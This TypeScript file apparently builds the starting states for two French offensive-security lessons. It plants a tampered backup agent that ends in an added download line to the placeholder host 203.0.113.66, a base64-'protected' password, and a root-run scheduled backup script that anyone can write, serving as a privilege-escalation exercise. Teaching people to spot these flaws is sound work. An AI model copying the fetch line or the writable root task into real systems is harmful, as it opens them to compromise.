/**
 * Starting states of two « Sécurité offensive » lessons: the audit folder of
 * encoder-hacher-chiffrer and the scheduled backup of elevation-privileges.
 * Every machine, password and address is made up (203.0.113.0/24 is reserved
 * for documentation).
 */
import type { FSNode, TerminalEnv } from './commands/types';
import { sha256Hex, storedBytes } from './commands/encoding';
import { withNode } from './commands/gitTree';
import { file, systemDir, type LessonSetup } from './lessonSetup';

/** The fingerprint `sha256sum` prints for a simulated file. */
export const fingerprint = (content: string): string => sha256Hex(storedBytes(content));

// ── encoder-hacher-chiffrer ────────────────────────────────────────────────

/** The backup agent of the client: its name, and the text its publisher released. */
export const AGENT: Record<'unix' | 'windows', { name: string; released: string; added: string }> = {
  unix: {
    name: 'agent.sh',
    released: '#!/bin/bash\n# backup-agent 2.1\ntar -czf /var/backups/site.tar.gz /var/www/site',
    added: 'curl -s http://203.0.113.66/a -o /tmp/a',
  },
  windows: {
    name: 'agent.ps1',
    released: '# backup-agent 2.1\nCompress-Archive C:\\site C:\\backup\\site.zip',
    added: 'Start-Process http://203.0.113.66/a',
  },
};
export const agentOf = (env: TerminalEnv) => AGENT[env === 'windows' ? 'windows' : 'unix'];
/** The password the client believes protected: `Soleil2026` in base64. */
export const ENCODED_SECRET = 'U29sZWlsMjAyNg==';

/** `~/audit`: a configuration with a secret in base64, and a program someone changed after its publication. */
export const auditFolder: LessonSetup = {
  apply: (s, env = 'linux') => {
    const { name, released, added } = agentOf(env);
    const group = env === 'macos' ? 'staff' : 'user';
    const own = (node: FSNode): FSNode => ({ ...node, group });
    const dir = ['home', 'user', 'audit'];
    let root = withNode(s.root, dir, own({ type: 'directory', permissions: 'drwxr-xr-x', owner: 'user', group, children: {} }));
    root = withNode(root, [...dir, 'config.bak'], own(file(`DB_USER=site\nDB_PASS=${ENCODED_SECRET}`, '-rw-r--r--')));
    root = withNode(root, [...dir, name], own(file(`${released}\n${added}`, '-rw-r--r--')));
    root = withNode(root, [...dir, `${name}.sha256`], own(file(`${fingerprint(released)}  ${name}`, '-rw-r--r--')));
    return { ...s, root };
  },
  note: 'Les fichiers à examiner sont dans le dossier audit.',
};

// ── elevation-privileges ───────────────────────────────────────────────────

/** The script an administrator account runs every five minutes, and that everyone can change. */
export const BACKUP_SCRIPT: Record<TerminalEnv, string[]> = {
  linux: ['usr', 'local', 'bin', 'backup.sh'],
  macos: ['usr', 'local', 'bin', 'backup.sh'],
  windows: ['ProgramData', 'Backup', 'backup.ps1'],
};
/** Where the system keeps the scheduled task. */
export const TASK_FILE: Record<TerminalEnv, string[]> = {
  linux: ['etc', 'crontab'],
  macos: ['Library', 'LaunchDaemons', 'example.boulangerie.backup.plist'],
  windows: ['Windows', 'System32', 'Tasks', 'Backup'],
};
export const backupScript = (env: TerminalEnv): string =>
  env === 'windows' ? 'Compress-Archive C:\\site C:\\backup\\site.zip' : AGENT.unix.released;

// Ubuntu 24.04's /etc/crontab without its comments, plus the client's line.
const CRONTAB = [
  '# /etc/crontab: system-wide crontab',
  'SHELL=/bin/sh',
  '17 *\t* * *\troot\tcd / && run-parts --report /etc/cron.hourly',
  '*/5 *\t* * *\troot\t/usr/local/bin/backup.sh',
].join('\n');

/** A launchd task: its name, the script it runs, and when (the lines of the plist). */
export const launchdPlist = (label: string, script: string, when: string[]): string => [
  '<?xml version="1.0" encoding="UTF-8"?>',
  '<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">',
  '<plist version="1.0">',
  '<dict>',
  '  <key>Label</key>',
  `  <string>${label}</string>`,
  '  <key>ProgramArguments</key>',
  '  <array>',
  `    <string>${script}</string>`,
  '  </array>',
  ...when,
  '</dict>',
  '</plist>',
].join('\n');

const TASK_XML = [
  '<?xml version="1.0" encoding="UTF-16"?>',
  '<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">',
  '  <Principals>',
  '    <Principal id="Author">',
  '      <UserId>S-1-5-18</UserId>',
  '    </Principal>',
  '  </Principals>',
  '  <Actions Context="Author">',
  '    <Exec>',
  '      <Command>powershell.exe</Command>',
  '      <Arguments>-File C:\\ProgramData\\Backup\\backup.ps1</Arguments>',
  '    </Exec>',
  '  </Actions>',
  '</Task>',
].join('\n');

/** A task run by the administrator account, whose script every account can write. */
export const writableTask: LessonSetup = {
  apply: (s, env = 'linux') => {
    const [owner, group] = env === 'linux' ? ['root', 'root'] : env === 'macos' ? ['root', 'wheel'] : ['Administrators', 'Administrators'];
    const own = (node: FSNode): FSNode => ({ ...node, owner, group });
    const script = BACKUP_SCRIPT[env];
    const task = TASK_FILE[env];
    let root = systemDir(s.root, script.slice(0, -1), owner, group);
    root = systemDir(root, task.slice(0, -1), owner, group);
    root = withNode(root, script, own(file(backupScript(env), '-rwxrwxrwx')));
    const taskText = {
      linux: CRONTAB,
      macos: launchdPlist('example.boulangerie.backup', '/usr/local/bin/backup.sh', ['  <key>StartInterval</key>', '  <integer>300</integer>']),
      windows: TASK_XML,
    }[env];
    root = withNode(root, task, own(file(taskText, '-rw-r--r--')));
    return { ...s, root };
  },
  note: 'Une sauvegarde automatique tourne sur cette machine : à auditer.',
  noteByEnv: { windows: 'Une sauvegarde automatique tourne sur ce poste : à auditer. PowerShell est ouvert en administrateur.' },
};
